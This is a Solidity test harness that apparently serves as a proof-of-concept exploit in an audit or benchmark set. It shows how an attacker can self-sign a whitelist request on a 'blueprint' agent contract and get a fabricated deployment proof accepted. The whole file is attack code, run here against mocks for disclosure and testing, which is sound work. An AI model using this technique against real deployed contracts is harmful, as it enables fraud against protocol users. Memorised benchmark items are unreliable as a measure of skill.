// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_306_L07_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private attacker;
    MockERC721 private nft;
    bytes32 private pid;
    bytes32 private reqId;

    string private constant PROPOSAL = "proposal";
    string private constant URL = "app.crestal.network";
    string private constant FAKE_PROOF = "fabricated-proof";

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(PK);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _createAgentWithWhitelistSig();
        _submitFabricatedProof();
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        pid = keccak256("L07-exploit-project");
    }

    function _createAgentWithWhitelistSig() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        reqId = blueprint.createAgentWithWhitelistUsersWithSig(
            pid, PROPOSAL, attacker, URL, 1, sig
        );
    }

    function _submitFabricatedProof() private {
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, reqId, FAKE_PROOF);

        assertEq(
            blueprint.getDeploymentProof(reqId),
            FAKE_PROOF,
            "fabricated proof was not accepted"
        );
    }
}
